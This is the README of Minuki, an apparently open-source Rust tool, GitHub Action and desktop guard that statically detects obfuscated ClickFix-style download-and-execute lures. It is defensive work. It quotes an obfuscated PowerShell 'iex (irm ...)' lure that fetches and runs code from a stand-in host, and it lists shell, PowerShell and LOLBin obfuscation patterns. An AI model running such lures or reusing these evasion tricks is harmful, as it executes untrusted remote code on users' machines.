<p align="center">
  <img src="assets/icon.svg" alt="Tirion Minuki" width="96" height="96">
</p>

# Minuki Repo Shield

*見抜き — seeing right through a disguise.*

Minuki is an open-source Rust static command behavior engine, CLI, local desktop clipboard/shell guard (`minuki-guard`), and GitHub Action that catches obfuscated download-and-execute lures ("ClickFix", fake GitHub issue fixes, password-protected archive lures, and malicious copy-paste one-liners) on GitHub and on local Linux/Windows workstations.

## Why

A bot on GitHub got a friend to run an obfuscated `irm` command that downloaded an infostealer to his machine. If it can happen to someone as technically astute as him, it can happen to all of us. Minuki is backup for those days when we're distracted, tired or too burnt to see the pitfall.

Automated bots watch public repositories and reply to fresh issues with tailored messages asking the reader to paste an obfuscated PowerShell or shell one-liner, such as:

```text
iex (irm ("s{0}log.{1}" -f "ys","example"))
```

Minuki parses and evaluates these commands statically using `tree-sitter` syntax trees and an effect/dataflow graph without executing them or fetching remote URLs, checks account substance on flagged non-maintainer events, hides or removes malicious replies, and writes defanged indicators and a ready-to-file Trust & Safety summary to the job summary.

## Quick Start

Add `.github/workflows/minuki.yml` to any public repository. Start with `dry-run: "true"` to review planned actions in the job summary before moderating anything; remove `dry-run` once the reports look right.

```yaml
name: Minuki Repo Shield

on:
  issue_comment:
    types: [created, edited]
  issues:
    types: [opened, edited]
  pull_request_target:
    types: [opened, edited]
  pull_request_review:
    types: [submitted, edited]
  pull_request_review_comment:
    types: [created, edited]
  discussion:
    types: [created, edited]
  discussion_comment:
    types: [created, edited]

permissions:
  contents: read
  issues: write
  pull-requests: write
  discussions: write

jobs:
  shield:
    runs-on: ubuntu-latest
    timeout-minutes: 5
    # Fast skip for repo owners, members, and collaborators
    # (minuki also enforces maintainer bypass internally).
    if: >-
      (github.event_name == 'issue_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'pull_request_target' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.pull_request.author_association)) ||
      (github.event_name == 'pull_request_review' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.review.author_association)) ||
      (github.event_name == 'pull_request_review_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'discussion' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.discussion.author_association)) ||
      (github.event_name == 'discussion_comment' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.comment.author_association)) ||
      (github.event_name == 'issues' && !contains(fromJSON('["OWNER","MEMBER","COLLABORATOR"]'), github.event.issue.author_association))
    steps:
      - name: Inspect and neutralize ClickFix / malware replies
        uses: tirion-tools/minuki@v0.5.0
        with:
          github-token: ${{ secrets.GITHUB_TOKEN }}
          dry-run: "true"
          critical-action: minimize
          block-user: "false"
```

Because this workflow never checks out repository or PR code, `pull_request_target` only inspects the webhook JSON payload.

## Inputs

| Input | Default | Description |
| --- | --- | --- |
| `github-token` | `${{ github.token }}` | Token for minimizing/deleting comments, closing/locking spam issues/PRs/discussions, and checking actor substance on flagged events. |
| `block-token` | `""` | Optional PAT with user/org blocking permission (`MINUKI_BLOCK_TOKEN`). Only used when `block-user: "true"`. |
| `critical-action` | `minimize` | Action for `Alarm` comments from non-maintainers: `minimize` (safe default) or `delete`. |
| `block-user` | `"false"` | Opt-in automatic user/org blocking on `Alarm` payloads from `BotLike` / untrusted accounts. |
| `reputation` | `"true"` | Run lightweight `GITHUB_TOKEN`-safe REST actor-substance checks on flagged non-maintainer events (never runs on `Clean` comments). |
| `dry-run` | `"false"` | Report planned actions in the job summary without calling moderation APIs. |
| `allow-domains` | `""` | Comma- or newline-separated HTTPS addresses for your project's own installer scripts: a domain you own (`mytool.dev`) or a scoped repository path (`raw.githubusercontent.com/acme/tool`, `github.com/acme/tool/releases`). Shared hosts without a path are ignored, as are commit hashes, pull request refs, comment attachments, and HTTP URLs. |
| `sandbox` | `"true"` | Enable the Tier 2 air-gapped Wasm honey-sandbox (`wasmi` POSIX shell + Boa JS VM) for unresolved dynamic obfuscation (`"false"` runs Tier 1 static analysis only). |
| `version` | `v0.5.0` | Release tag of the prebuilt Linux binary to download and SHA-256 verify. |

## Outputs

| Output | Description |
| --- | --- |
| `severity` | Effective severity (`info`, `low`, `medium`, `high`, `critical`). |
| `verdict` | Behavior engine verdict (`clean`, `uncertain`, `suspicious`, `alarm`). |
| `actor_profile` | Observed GitHub actor profile (`maintainer`, `established`, `low_history`, `bot_like`, `unknown`). |
| `content_action` | Moderation action taken on the comment, issue, PR, review, or discussion. |
| `block_action` | User/org blocking outcome (`no_action`, `skipped_disabled`, `blocked_from_org:...`, etc.). |
| `author` | GitHub login of the inspected event author. |

## Moderation Policy

Actor checks run **only** on flagged non-maintainer comments (zero extra API calls on clean comments), persist nothing, and degrade safely to `Unknown` on API errors. Reputation never acts alone on a `Clean` comment, and good history never clears an `Alarm`.

| `libminuki` Verdict | `Maintainer` (`OWNER`/`MEMBER`/`COLLAB`) | `Established` | `LowHistory` / `Unknown` | `BotLike` |
| --- | --- | --- | --- | --- |
| **Alarm** *(obfuscated/hidden download-and-exec, ClickFix lure + download, credential exfil)* | Warn in summary only | Minimize comment as `SPAM` (never auto-deletes or blocks) | Minimize as `SPAM` (or `delete` if configured) / close+lock spam thread | Minimize/delete + close+lock + block user (if `block-user: "true"`) |
| **Suspicious** *(unobfuscated download-and-exec or standalone tampering)* | Warn in summary only | Report in summary only | Minimize comment as `SPAM` / report-only on issues, PRs, and discussions (never auto-blocks) | Minimize comment as `SPAM` / report-only on issues, PRs, and discussions |
| **Archive-password lure** *(untrusted archive/file-host link + nearby archive password)* | Warn in summary only | Report in summary only | Report in summary only | Report in summary only |
| **Uncertain** *(parse/eval limit hit or truncated input; safety-net `possible_missed_link` is always report-only)* | No action | No action | Report in summary only | Minimize as `SPAM` for review (report-only for `possible_missed_link`; never deletes/blocks) |
| **Clean** *(including allowlisted official installers such as `rustup`, Homebrew, `uv`, Docker)* | No action | No action | No action | No action |

## What It Detects

- **PowerShell (`tree-sitter-powershell`):** backticks, `-f` format strings, string concatenation, `[char[]]` / `-join` / `[string]::Join`, `.Replace(...)`, negative reverse slices, `ForEach-Object` hex/XOR decoding, UTF-16LE `-EncodedCommand`, `[Convert]::FromBase64String`, pure-Rust `GzipStream`/`DeflateStream` decompression, `[ScriptBlock]::Create`, wildcard `gcm` lookups only when invoked (`&(...)`), and `Net.WebClient` cradles.
- **POSIX & macOS (`tree-sitter-bash`):** `base64 -d | sh`, `xxd -r -p | sh`, ANSI-C hex quotes, quote/backslash/newline and empty-variable (`$@`, `$*`, `${x}`, `$()`) command splitting, `$IFS` separators, Bash brace expansion, globbed binary paths at command position (`/???/c?rl`), process substitution (`bash <(curl ...)`), here-strings (`sh<<<$(curl ...)`), file-descriptor/socket cradles (`/dev/tcp`, `nc`/`openssl` pipes), inline interpreter eval-fetch (`python`/`node`/`php`/`perl`/`ruby`), linked two-step download-then-execute chains across code blocks (including `mv`/`cp`/`cat`/`tee`), `osascript`, and Gatekeeper quarantine stripping (`xattr -d com.apple.quarantine`).
- **JavaScript (`tree-sitter-javascript`, default Cargo feature `js`):** variable/string concatenation, `atob`, `Buffer.from(..., 'base64')`, `String.fromCharCode`, `fetch` + `eval`, and `child_process.execSync` unfolding (consumers such as offline email scanners can disable with `--no-default-features`).
- **Windows `cmd` / LOLBins & Social Lures:** `^` caret escaping, `%COMSPEC%` slicing, `mshta`, `msiexec`, `certutil`, `bitsadmin`, `regsvr32`, `rundll32`, `conhost --headless`, `finger.exe`, DNS-TXT cradles, public WebDAV UNC paths, FileFix Explorer address-bar lures, and password-protected archive lures (untrusted archive/file-host link + explicit archive password in the same comment).
- **Tier 2 air-gapped Wasm honey-sandbox (`minuki-sandbox`, optional `--features sandbox` in `minuki-cli`, never compiled into `libminuki`):** runs pure-Rust `wasm32-wasip1` guests (POSIX honey-shell via `brush-parser` and ES2024 JS VM via `boa_engine`) inside `wasmi` with `#![forbid(unsafe_code)]`, zero JIT, zero host network/filesystem/clock/env, hard fuel and memory caps, and per-invocation nonced taint tracking to crack ROT13 (`tr a-z n-za-m`), parameter slicing (`${u//Z/}`, `${u:1}`), shell functions/`awk`/`xargs`, XOR-packed `eval → child_process.execSync`, `fetch().then(eval)`, and prototype-constructor escapes.
- **Unicode & HTML/Markdown evasion:** bidirectional overrides, ASCII-wedged zero-width characters (ignoring ordinary emoji ZWJ and Persian/Arabic ZWNJ), UTS #39 homoglyphs (including single-letter Cyrillic/Greek Windows switches like `/і`), fullwidth ASCII operators, Unicode modifier/compatibility CLI flags (`msiexec.exe -Q /paᶜKᵃGe`), CommonMark emphasis splits (`_curl_`, `**c**url`), HTML `<pre>` entities, and split inline tags.

## Security & Trust

- **Static analysis only.** Never executes inspected commands and never fetches URLs found in comments.
- **Stable Rust, single binary.** `libminuki` compiles with `#![forbid(unsafe_code)]`, zero network calls, and 100% stable Rust (`~410 µs` release p99 across the 151-case corpus).
- **Verified release binaries.** The Action downloads `minuki-linux-x86_64`, verifies its SHA-256 checksum before running, and every release publishes SLSA build provenance attestations.
- **Zero telemetry.** No analytics, phone-home calls, or stored user profiles.
- **Tested against real GitHub traffic.** Pre-release validation runs across `32,833` real public GitHub comments from two independent GH Archive slices (`2025-01-15-15` and `2025-02-15-15`: `14` High/Critical flags — `11` unverified `raw.githubusercontent.com`/`github.com`/`dl.pipecdn.app` `curl|sh`/`irm|iex` scripts including `1` hidden-window WSL snippet, `2` OS security-weakening commands `xattr`/`DisableRealtimeMonitoring`, and `1` SSH key read), `8,200` metamorphic variation checks (`0` failures), a synthetic obfuscation + WAF matrix (`25/25`), `.example`-sanitized MIT Atomic Red Team templates (`6/6`), `proptest` invariants, and 2,000+ mutated fuzz inputs.
- **Honest limits.** Stops copy-paste download-and-execute lures, ClickFix bots, and archive-password lures; it does not replace OS sandboxing, antivirus, or patching.

## Local CLI, Browser Shield & Consumer Desktop Protection

Prebuilt installers and binaries — **Ubuntu `.deb`** (`minuki_<version>_amd64.deb`), **Windows user-scope installer** (`minuki-<version>-windows-x86_64-setup.exe`), **MV3 Browser Shield zip** (`minuki-browser-shield-v<version>.zip` for Chrome, Edge, Brave, Firefox, and Safari macOS/iOS), and standalone Linux/Windows binaries — are attached to every release with an **Ed25519-signed release manifest**, SHA-256 checksums, and SLSA build provenance attestations.

Included Consumer Shield pillars:
- **`minuki-guard`** — Offline clipboard & shell Enter-key ClickFix protection (with OS self-defense).
- **`browser-extension/` (`minuki-wasm-browser`)** — Portable MV3 extension built on pure-Rust WebAssembly + `tirion-tools/libmaillookalike v0.2.0` (Checkout Magecart credit-card skimmer blocking, Fake-CAPTCHA / ClickFix guard, Chromium 156 IDN spoof & brand lookalike checks, signed `TBLK\x01` offline blocklist).
- **`minuki-vault`** — Canary credential tripwires, real browser/SSH vault protection, process-attributed endpoint egress correlation (zero router access, zero kernel driver), honest 3-step recovery playbook, and anti-brick containment.
- **`minuki-radar`** — Unprivileged home device fingerprinter (PC OS/browsers, router Dropbear/OpenSSH/`dnsmasq`/UPnP port-forwards, passive mDNS Apple/IoT, RTSP cameras) matched against a 6-hourly Ed25519-signed consumer advisory feed.
- **`minuki-desktop`** — Calm plain-English loopback-authenticated 4-pillar dashboard (`127.0.0.1`, 256-bit session token, zero Electron bloat) + `minuki-selfdefense` anti-tamper protection.

```bash
# Ubuntu / Debian (.deb — bundles all 5 binaries + auto-resurrecting systemd units)
sudo apt install ./minuki_0.5.0_amd64.deb
systemctl --user enable --now minuki-guard.service minuki-vault.service minuki-radar.timer minuki-update.timer
minuki install-hooks --bin /usr/bin/minuki
minuki-desktop   # open the calm plain-English dashboard

# Check for or apply cryptographically signed updates anytime
minuki update --check
minuki update
```

See [docs/desktop-guard.md](docs/desktop-guard.md) for Windows installer setup, user-scope Linux install (`packaging/linux/install.sh`), sandboxed update timers (`minuki install-updater`), password-manager exclusions, and GNOME Wayland notes.

## Documentation

- [docs/desktop-guard.md](docs/desktop-guard.md) — local Linux & Windows clipboard guard (`minuki-guard`) and shell `Enter`-key pre-exec hooks.
- [docs/github-shield-setup.md](docs/github-shield-setup.md) — detailed Action setup, `MINUKI_BLOCK_TOKEN` permissions, and personal vs. org blocking.
- [docs/threat-watch.md](docs/threat-watch.md) — daily automated upstream threat-watch sources.
- [ARCHITECTURE.md](ARCHITECTURE.md) — 5-stage `libminuki` behavior engine and `minuki-cli` policy design.
- [ROADMAP.md](ROADMAP.md) — shipped milestones and upcoming ecosystem integrations.
- [SECURITY.md](SECURITY.md) — vulnerability reporting and verification.
- [CHANGELOG.md](CHANGELOG.md) — release history.
- [tirion.tools/minuki/advisories](https://tirion.tools/minuki/advisories) — public detection and hardening log.

## License

GPL-3.0-or-later. See [LICENSE](LICENSE).
